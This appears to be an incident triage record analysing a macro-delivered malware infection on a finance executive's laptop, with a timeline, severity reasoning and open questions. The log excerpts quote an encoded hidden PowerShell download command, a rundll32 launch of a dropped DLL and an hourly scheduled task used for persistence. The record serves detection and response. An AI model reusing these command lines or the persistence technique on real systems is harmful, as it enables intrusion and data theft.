# Triage record: T-006

| Field | Value |
| --- | --- |
| Category | `product_behavior` (partner disputes the isolation of `NFB-LT-03`); the underlying detection is real malware with persistence |
| Severity | High |
| Severity basis | High criterion "Malware executed on one host and not yet contained (it can still run or connect out)". The malware was run by a macro, and its scheduled task `\OneDriveSyncHelper` has re-launched it every hour since isolation, so it can still run. Network isolation is what stops it connecting out. The category default (Medium) is exceeded because the evidence meets a higher criterion. Finance/executive modifier (the CFO's laptop) **not** applied: no log shows the attacker with a working session (every connection since 19:49 UTC was blocked, and no sign-in from `203.0.113.60`). It would apply if isolation were lifted before cleanup or a successful connection or sign-in appeared. |
| Confidence | High: the logs directly show the macro launching PowerShell, the scheduled task, the hourly re-launches and the blocked connections, and nothing points the other way |
| Affected | `diane.prescott@northgatefreight.example.com` (the partner calls Diane the CFO), host `NFB-LT-03` |
| Attacker access now | No working connection seen, as of 2026-12-31T12:47:58Z (latest blocked attempt). The persistence is still in place and still launching hourly. |

## Summary
A macro in `Q4_Accruals_Final.xlsm`, opened from an Outlook attachment, started hidden PowerShell on `NFB-LT-03` and connected to `203.0.113.60`, a hosting-provider address. The SOC isolated the host at 19:49 UTC. The logs show the malware had also created a scheduled task, `\OneDriveSyncHelper`, which the SOC finding does not mention. It has re-launched `rundll32.exe` hourly since isolation, and each attempt to connect out was blocked. The host must not be released until the task and `upd.dll` are removed and a full hourly cycle passes without launches.

## Evidence

| Time (UTC) | What | Source |
| --- | --- | --- |
| 2026-12-30T19:46:12Z | `EXCEL.EXE` (parent `OUTLOOK.EXE`) opened `...\Content.Outlook\X7Q2M9K1\Q4_Accruals_Final.xlsm` as `diane.prescott` | log:windows_security 2026-12-30T19:46:12Z |
| 2026-12-30T19:46:51Z | `powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQARgBpAGwAZQAoAA==` launched by `EXCEL.EXE` | log:windows_security 2026-12-30T19:46:51Z |
| 2026-12-30T19:47:03Z | Allowed outbound connection (event 5156) from `powershell.exe` to `203.0.113.60`:443 | log:windows_security 2026-12-30T19:47:03Z |
| 2026-12-30T19:47:40Z | `rundll32.exe C:\Users\diane.prescott\AppData\Local\Temp\upd.dll,Start` launched by `powershell.exe` | log:windows_security 2026-12-30T19:47:40Z |
| 2026-12-30T19:47:52Z | Scheduled task `\OneDriveSyncHelper` created (event 4698), repeating every hour (`PT1H`), running `rundll32.exe C:\Users\diane.prescott\AppData\Local\Temp\upd.dll,Start` | log:windows_security 2026-12-30T19:47:52Z |
| 2026-12-30T19:48:05Z | Allowed outbound connection (event 5156) from `rundll32.exe` to `203.0.113.60`:443 | log:windows_security 2026-12-30T19:48:05Z |
| 2026-12-30T19:49:00Z (as reported; the finding gives the time to the minute) | SOC isolated `NFB-LT-03` and terminated the PowerShell and `rundll32` processes | ticket:soc_finding |
| 2026-12-30T20:47:52Z to 2026-12-31T12:47:52Z | `rundll32.exe ...\upd.dll,Start` launched by `svchost.exe`, once an hour at :47:52 (17 launches) | log:windows_security 2026-12-30T20:47:52Z to 2026-12-31T12:47:52Z |
| 2026-12-30T20:47:57Z to 2026-12-31T12:47:58Z | Blocked outbound connection (event 5157) from `rundll32.exe` to `203.0.113.60`:443 after each launch (17 blocks) | log:windows_security 2026-12-31T12:47:58Z (latest) |
| n/a | `203.0.113.60`: Vltava Hosting, AS65538, Prague, tagged hosting; no prior connections from this client | ip_intel |
| 2026-12-30T14:38:16Z | Last `diane.prescott` sign-in in the logs; from `198.51.100.240`, which is the office connection (Peachtree Business Fiber, Atlanta). Earlier sign-ins from `198.51.100.240` and `198.51.100.241` (Magnolia Wireless, mobile, Atlanta) | log:entra_signins; ip_intel |
| 2026-12-31T13:20:00Z | Partner says the laptop was isolated "yesterday afternoon", Diane could not finish year-end accruals, their controller is upset and nobody called first; asks for release | ticket:partner_message |

## Beyond the SOC report
- The persistence: scheduled task `\OneDriveSyncHelper` (event 4698 at 2026-12-30T19:47:52Z). The SOC's action list covers the processes but not this task, so it survived and has re-launched `upd.dll` hourly. The latest launch the logs show is 2026-12-31T12:47:52Z, and the next is due about 13:47:52Z.
- The blocked connections show isolation is holding. They also show the malware is still trying to reach `203.0.113.60`.
- Two connections to `203.0.113.60` (19:47:03Z from PowerShell, 19:48:05Z from `rundll32.exe`) were allowed before isolation.

## Ruled out
- The logs we have show no sign-in to Entra from `203.0.113.60`, and no Entra sign-in for `diane.prescott` after 2026-12-30T14:38:16Z.
- In the Entra sign-in logs from 2026-12-30T19:00:00Z onward, the logs we have show no sign-in from `203.0.113.60` for any user. Those entries are other staff from `198.51.100.241` and `198.51.100.240`.
- The logs we have show no connection to `203.0.113.60` on any host other than `NFB-LT-03`. We only have logs for `NFB-LT-03`, so other computers are not covered.

## Unknown
- What `upd.dll` does and what the attacker did in the two allowed connections (19:47:03Z, 19:48:05Z). The command line is truncated, so the full PowerShell payload isn't visible. It decodes to the start of a `DownloadFile(` call. Endpoint forensics through the SOC agent would answer this.
- Whether credentials, files or email on `NFB-LT-03` were taken. The logs we have don't show either way.
- Who else received the email with `Q4_Accruals_Final.xlsm`. Message trace in Microsoft 365 would answer this.
- Whether the file was a spoofed or compromised sender. Not reviewed (no mail logs in this ticket).
